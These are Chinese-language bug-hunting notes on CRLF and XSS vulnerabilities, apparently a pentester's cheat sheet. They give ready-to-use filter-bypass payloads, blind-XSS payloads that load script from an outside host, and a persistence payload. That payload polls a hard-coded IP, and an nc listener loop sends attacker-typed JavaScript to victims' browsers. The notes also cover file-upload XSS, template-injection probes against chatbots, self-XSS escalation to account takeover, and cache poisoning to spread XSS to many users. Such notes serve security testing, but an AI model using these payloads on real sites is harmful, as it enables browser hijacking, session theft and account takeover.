挖掘技巧
================================

基础
--------------------------------
挖掘此类漏洞，依旧要遵循亘古不变的原则，观察我们的输入“输入“和“输出”位置，对于CRLF则是观察返回的各种类型的协议头.

1、尝试插入 ``<u>test</u>`` , ``<h1>test</h1>`` 等观察是否转义。

2、观察输出是否在返回头中，查看输入，可能是在 **URL值** 和 **参数** 、 **cookie头** 中。在过往的挖掘过程中，最常见的两种情况是使用输入参数创建 Cookie和302跳转location处。

3、提交%0D%0A字符，验证服务器是否响应%0D%0A，若过滤可以通过双重编码绕过。

4、漏洞利用，使杀伤最大化，将漏洞转化为HTML注入，XSS，缓存等。

浏览器原理
--------------------------------
+ 判定顺序
    -  1. ``Content-Disposition: attachment`` --->强制下载，不渲染（最硬的闸）
    -  2. ``类型缺失 / 未知 / 泛型（octet-stream、text/plain 等）`` --->内容嗅探，可能被判成 HTML（nosniff 可禁止）
    -  3. ``按Content-Type 选渲染器`` --->HTML / XML / SVG / 图片 / 媒体 / PDF / 下载 │
    -  4. ``渲染上下文 + CSP / sandbox`` --->决定脚本是否真的执行 
+ 能执行脚本的 Content-Type
    - ``text/html``
    - ``application/xhtml+xml``
    - ``image/svg+xml``
    - ``application/xml``
    - ``application/pdf``
    - ``text/xml``
    - ``video/mp2t`` : iOS WebKit 当 HTML │ ✅（仅 iOS）

绕过
--------------------------------
- 前提
    + 输出最好位于 JS 中，即 <script> 标签内。
    + 如果输出在非 script 的 HTML 上下文中，且 < > ' " \ 等都被转义，通常基本可以放弃。
- JS 变量中单引号和反斜杠被转义
    + 单引号前被加 \，反斜杠本身也被转义，难以直接闭合。
    + 观察到上下文中有 document.write。
    + 在 document.write 中，<img>、<svg>、<iframe> 等标签可能受限，优先考虑闭合 <script>： ``</script><script>alert(document.domain)</script>``
- JS 变量中双引号和 <> 被实体化
    + 双引号和尖括号被实体化，但反斜杠未处理,利用反斜杠进行闭合。
    + ``\'-alert(111)//``
- 单引号、双引号、<、>、\ 全部被 Unicode 转义
    + 输入位于模板字符串中。
    + 常规闭合和标签注入受限。
    + 利用模板字符串插值语法： ``${alert(1)}``
- 非 script 标签中单双引号、<>、\ 全部被转义
    + 正常情况下基本GG。
    + 通过构造合法 JS 语法、闭合上下文字符串/对象、使用逗号运算符、throw、覆盖 toString、window+'' 等方式构造 Payload。
    + ``&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'``

技巧
--------------------------------
+ 盲存储类XSS
    - payload不会在前端立即触发，而是在后台系统、管理员面板等场景下由其他用户（如管理员）触发。
    - 红线：官方推荐使用 console.log() 来验证漏洞，或者仅允许外带domain信息， ``禁止弹框`` 。
    - payload： ``"><script src=https://me.xss.ht></script>`` ， ``"><imgsrc=//me.xss.ht>``
+ APK在线分析
    - 对于apk中某些属性的页面显示，可能存在存储型xss的可能。
+ 文件上传型
    - pdf 文件上传XSS:需要google浏览器
    - svg文件上传XSS
    - html文件上传XSS
    - swf文件上传XSS
    - xml文件上传XSS
    - 上传图片
        ::

            如果上传数据是：data:image/png;base64,PGltZyBzcmM9MSBvbmVycm9yPWFsZXJ0KDEpPg==
            可以修改为：data:text/html;base64,PGltZyBzcmM9MSBvbmVycm9yPWFsZXJ0KDEpPg==
+ agent聊天机器人
    - 判断xss： ``<u>test</u>``
    - 返回昵称： ``Hi {{your_name}}``
    - SSTI: ``Hi {{your_name}}`` 变为 ``Hi {{7*7}}`` ,返回 ``Hi 49``
    - ``{{7*7}} 或 ${7*7} 或 <%= 7*7 %>``
+ 反射型XSS持久化
    - payload： ``<script>setInterval(function(){d=document;z=d.createElement("script");z.src="//198.2.235.223:8888";d.body.appendChild(z)},5)</script>``
    - vps上运行： ``while :; do printf "ZephrFishHackerOne>$ "; read c; echo $c | nc -vvlp 8888 >/dev/null; done`` , 如输入 ``alert('x')`` ,客户端就会弹出x。
    - payload的意思是每隔5秒钟就向当前页面的body注入一段script，这个script会向vps发送一个请求，vps上监听8888端口，收到请求后会在控制台打印 ``ZephrFishHackerOne>$``，等待输入命令，输入命令后会发送到客户端执行。
+ 常见场景
    - 在线客服
    - 个人资料修改
    - 评论区
    - 文本编辑器（所有功能）
    - 重定向： ``redirect_to=javascript:alert(document.domain)``
    - web缓存欺骗xss
    - ``javascript:alert(document.domain)`` ->生成二维码->手机浏览器打开网站->扫描二维码->弹框
+ 命令
    - ``echo https://www.example.com/ | gau | gf xss| uro | Gxss | kxss | tee xss_output.txt``
    - ``python loxs.py``

self-xss升级为有效漏洞的方法
--------------------------------
+ Self-XSS + CSRF → 有效存储型 XSS / 账户接管 (ATO)
+ 利用 credentialless iframes 将存储型 Self-XSS 通用化
    - 利用前提：登录接口无 CSRF 防护；只有chrome浏览器有credentialless属性机制
    - cookie 属性决定「偷到会话」还是「只能冒用操作」
+ 通过缓存投毒将反射型 Self-XSS 变为大规模存储型 XSS
    - 找到一个反射型Self-XSS，其响应头包含Cache-Control: public等可缓存指令。
    - 找到一个未被纳入缓存键（unkeyed） 的输入点（如X-Forwarded-Host头），该输入能影响响应体。
    - 通过这个未键控的输入点发送包含XSS Payload的请求。CDN会缓存这个被污染的响应。
    - 在缓存有效期（TTL）内，所有访问该CDN边缘节点的用户都会收到这个包含恶意脚本的响应，无需任何个体交互。